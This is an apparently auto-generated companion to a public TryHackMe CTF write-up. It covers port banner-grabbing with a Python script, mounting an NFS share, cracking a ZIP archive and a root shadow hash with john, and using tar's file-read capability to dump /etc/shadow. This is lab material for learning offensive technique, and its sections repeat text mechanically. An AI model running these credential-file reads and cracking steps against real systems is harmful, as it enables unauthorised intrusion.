# The Server From Hell

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7D93FCB418F650DE`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/The-Server-From-Hell/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/The-Server-From-Hell/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe The Server From Hell room, you'll learn: Writing custom python script to bruteforce open ports, NFS enumeration, privilege escalation via tar's capabilities! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe The Server From Hell room, you'll learn: Writing custom python script to bruteforce open ports, NFS enumeration, privilege escalation via tar's capabilities! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for The Server From Hell and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- Port 1337
- Port 1337 (command 2)
- Port 1337 (command 3)

## Tools

netcat, python, file, john

## Phases

### analysis: Background

Face a server that feels as if it was configured and deployed by Satan himself. Can you escalate to root? Difficulty: Medium Overall difficulty for me: Very easy Initial foothold: Very easy Privilege escalation: Very easy

**Expected:** Start at port 1337 and enumerate your way.
Good luck.

### analysis: Port 1337

Let's start at port 1337 as this room's description! We can connect to a open port via nc: The trollface is hiding in the first 100 ports... Hmm... Why not writing a simple python script to automate this process? :D Output: If you look closer, it has a hint: Let's use nc to connect to port 12345! Note: NFS standard port is on 2049.

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# nc -nv $RHOSTS 1337
(UNKNOWN) [{target_ip}] 1337 (?) open
Welcome traveller, to the beginning of your journey
To begin, find the trollface
Legend says he's hiding in the first 100 ports
Try printing the banners from the ports

**Expected:** 550 12345 0f7000f800770008777 go to port 12345 80008f7f700880cf00

### analysis: Port 1337 (command 2)

Let's start at port 1337 as this room's description! We can connect to a open port via nc: The trollface is hiding in the first 100 ports... Hmm... Why not writing a simple python script to automate this process? :D Output: If you look closer, it has a hint: Let's use nc to connect to port 12345! Note: NFS standard port is on 2049.

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# nc -nv $RHOSTS 1          
(UNKNOWN) [{target_ip}] 1 (tcpmux) open
550 12345 0000000000000000000000000000000000000000000000000000000                                                                                               

┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# nc -nv $RHOSTS 2   
(UNKNOWN) [{target_ip}] 2 (?) open
550 12345 0000000000000000000000000000000000000000000000000000000

**Expected:** 550 12345 0f7000f800770008777 go to port 12345 80008f7f700880cf00

### analysis: Port 1337 (command 3)

Let's start at port 1337 as this room's description! We can connect to a open port via nc: The trollface is hiding in the first 100 ports... Hmm... Why not writing a simple python script to automate this process? :D Output: If you look closer, it has a hint: Let's use nc to connect to port 12345! Note: NFS standard port is on 2049.

```py
#!/usr/bin/env python3

import socket

rhost = "{target_ip}"

for port in range(1, 101):
	s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
	s.connect((rhost, port))
	msg = s.recv(1024)
	print(msg.decode('utf-8'))
	s.close()
```

**Expected:** 550 12345 0f7000f800770008777 go to port 12345 80008f7f700880cf00

### analysis: NFS on Port 2049

Show mounted share via showmount: Found /home/nfs mount! Mounting share via mount: Let's cp that backup.zip! Let's unzip it: Ahh... It needs a password. We can use zip2john and john to crack it! Found the ZIP password! Let's unzip that! Found private SSH key! (id_rsa) Now, we found a username called hades, and his private SSH key! flag.txt:

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# showmount -e $RHOSTS      
Export list for {target_ip}:
/home/nfs *

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# ls -lah nfs-share 
[...]
-rw-r--r-- 1 root   root    4.5K Sep 15  2020 backup.zip
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# unzip backup.zip 
Archive:  backup.zip
   creating: home/hades/.ssh/
[backup.zip] home/hades/.ssh/id_rsa password: 
   <REDACTED_SECRET> home/hades/.ssh/id_rsa  incorrect password
   skipping: home/hades/.ssh/hint.txt  incorrect password
   skipping: home/hades/.ssh/authorized_keys  incorrect password
   skipping: home/hades/.ssh/flag.txt  incorrect password
   skipping: home/hades/.ssh/id_rsa.pub  incorrect password
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# zip2john backup.zip > backup.hash

┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt backup.hash 
[...]
{Redacted}          (backup.zip)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# unzip backup.zip
Archive:  backup.zip
[backup.zip] home/hades/.ssh/id_rsa password: 
  <REDACTED_SECRET> home/hades/.ssh/id_rsa  
 extracting: home/hades/.ssh/hint.txt  
  inflating: home/hades/.ssh/authorized_keys  
 extracting: home/hades/.ssh/flag.txt

### analysis: NFS on Port 2049 (command 2)

Show mounted share via showmount: Found /home/nfs mount! Mounting share via mount: Let's cp that backup.zip! Let's unzip it: Ahh... It needs a password. We can use zip2john and john to crack it! Found the ZIP password! Let's unzip that! Found private SSH key! (id_rsa) Now, we found a username called hades, and his private SSH key! flag.txt:

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# mkdir nfs-share
                                                                                               
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# mount -t nfs $RHOSTS:/home/nfs ./nfs-share

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# ls -lah nfs-share 
[...]
-rw-r--r-- 1 root   root    4.5K Sep 15  2020 backup.zip
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# unzip backup.zip 
Archive:  backup.zip
   creating: home/hades/.ssh/
[backup.zip] home/hades/.ssh/id_rsa password: 
   <REDACTED_SECRET> home/hades/.ssh/id_rsa  incorrect password
   skipping: home/hades/.ssh/hint.txt  incorrect password
   skipping: home/hades/.ssh/authorized_keys  incorrect password
   skipping: home/hades/.ssh/flag.txt  incorrect password
   skipping: home/hades/.ssh/id_rsa.pub  incorrect password
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# zip2john backup.zip > backup.hash

┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt backup.hash 
[...]
{Redacted}          (backup.zip)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# unzip backup.zip
Archive:  backup.zip
[backup.zip] home/hades/.ssh/id_rsa password: 
  <REDACTED_SECRET> home/hades/.ssh/id_rsa  
 extracting: home/hades/.ssh/hint.txt  
  inflating: home/hades/.ssh/authorized_keys  
 extracting: home/hades/.ssh/flag.txt

### analysis: NFS on Port 2049 (command 3)

Show mounted share via showmount: Found /home/nfs mount! Mounting share via mount: Let's cp that backup.zip! Let's unzip it: Ahh... It needs a password. We can use zip2john and john to crack it! Found the ZIP password! Let's unzip that! Found private SSH key! (id_rsa) Now, we found a username called hades, and his private SSH key! flag.txt:

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# cp nfs-share/backup.zip .     
                                                                                               
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# file backup.zip 
backup.zip: Zip archive data, at least v1.0 to extract, compression method=store

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# ls -lah nfs-share 
[...]
-rw-r--r-- 1 root   root    4.5K Sep 15  2020 backup.zip
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# unzip backup.zip 
Archive:  backup.zip
   creating: home/hades/.ssh/
[backup.zip] home/hades/.ssh/id_rsa password: 
   <REDACTED_SECRET> home/hades/.ssh/id_rsa  incorrect password
   skipping: home/hades/.ssh/hint.txt  incorrect password
   skipping: home/hades/.ssh/authorized_keys  incorrect password
   skipping: home/hades/.ssh/flag.txt  incorrect password
   skipping: home/hades/.ssh/id_rsa.pub  incorrect password
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# zip2john backup.zip > backup.hash

┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt backup.hash 
[...]
{Redacted}          (backup.zip)
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# unzip backup.zip
Archive:  backup.zip
[backup.zip] home/hades/.ssh/id_rsa password: 
  <REDACTED_SECRET> home/hades/.ssh/id_rsa  
 extracting: home/hades/.ssh/hint.txt  
  inflating: home/hades/.ssh/authorized_keys  
 extracting: home/hades/.ssh/flag.txt

### analysis: hades to root

By enumerating manaully, I found the tar binary has a weird capabilities: Capabilities: cap_dac_read_search allows to ignore the read permission bits and does also allow to execute the system call open_by_handle_at which can be used to read outside a container chroot. (Source: StackOverflow) According to GTFOBins, we can reads data from files: Which means I can read /etc/shadow?? Yes I can! :D Now, my theroy is: If user hades has a private SSH key, then user root should also has it! Nope... Hmm.

Documented artifact:
hades@hell:~$ tar xf /root/.ssh/id_rsa -I '/bin/sh -c "cat 1>&2"'
tar (child): /root/.ssh/id_rsa: Cannot open: No such file or directory
tar (child): Error is not recoverable: exiting now
/bin/tar: Child returned status 2
/bin/tar: Error is not recoverable: exiting now

**Expected:** hades@hell:~$ getcap -r / 2>/dev/null
[...]
/bin/tar = cap_dac_read_search+ep
...
hades@hell:~$ tar xf /etc/shadow -I '/bin/sh -c "cat 1>&2"'
root:$6$gOnbjpUs${Redacted}/h9dOgaDaphveFY9ScIetMiI8F/XOnTxJxi1:18520:0:99999:7:::
[...]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# nano root.hash  
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt root.hash        
[...]
{Redacted}         (root)
...
hades@hell:~$ su root
Password: 
<REDACTED_SECRET> whoami;hostname;id;ip a
root
hell
uid=0(root) gid=0(root) groups=0(root)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:2b:4b:69:b7:5b brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 3096sec preferred_lft 3096sec
    inet6 fe80::2b:4bff:fe69:b75b/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: hades to root (command 2)

By enumerating manaully, I found the tar binary has a weird capabilities: Capabilities: cap_dac_read_search allows to ignore the read permission bits and does also allow to execute the system call open_by_handle_at which can be used to read outside a container chroot. (Source: StackOverflow) According to GTFOBins, we can reads data from files: Which means I can read /etc/shadow?? Yes I can! :D Now, my theroy is: If user hades has a private SSH key, then user root should also has it! Nope... Hmm.

Documented artifact:
root@hell:~# cat /root/root.txt 
<REDACTED_FLAG>

**Expected:** hades@hell:~$ getcap -r / 2>/dev/null
[...]
/bin/tar = cap_dac_read_search+ep
...
hades@hell:~$ tar xf /etc/shadow -I '/bin/sh -c "cat 1>&2"'
root:$6$gOnbjpUs${Redacted}/h9dOgaDaphveFY9ScIetMiI8F/XOnTxJxi1:18520:0:99999:7:::
[...]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# nano root.hash  
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/The-Server-From-Hell]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt root.hash        
[...]
{Redacted}         (root)
...
hades@hell:~$ su root
Password: 
<REDACTED_SECRET> whoami;hostname;id;ip a
root
hell
uid=0(root) gid=0(root) groups=0(root)
[...]
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:2b:4b:69:b7:5b brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 3096sec preferred_lft 3096sec
    inet6 fe80::2b:4bff:fe69:b75b/64 scope link 
       valid_lft forever preferred_lft forever

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/The-Server-From-Hell/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/The-Server-From-Hell/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
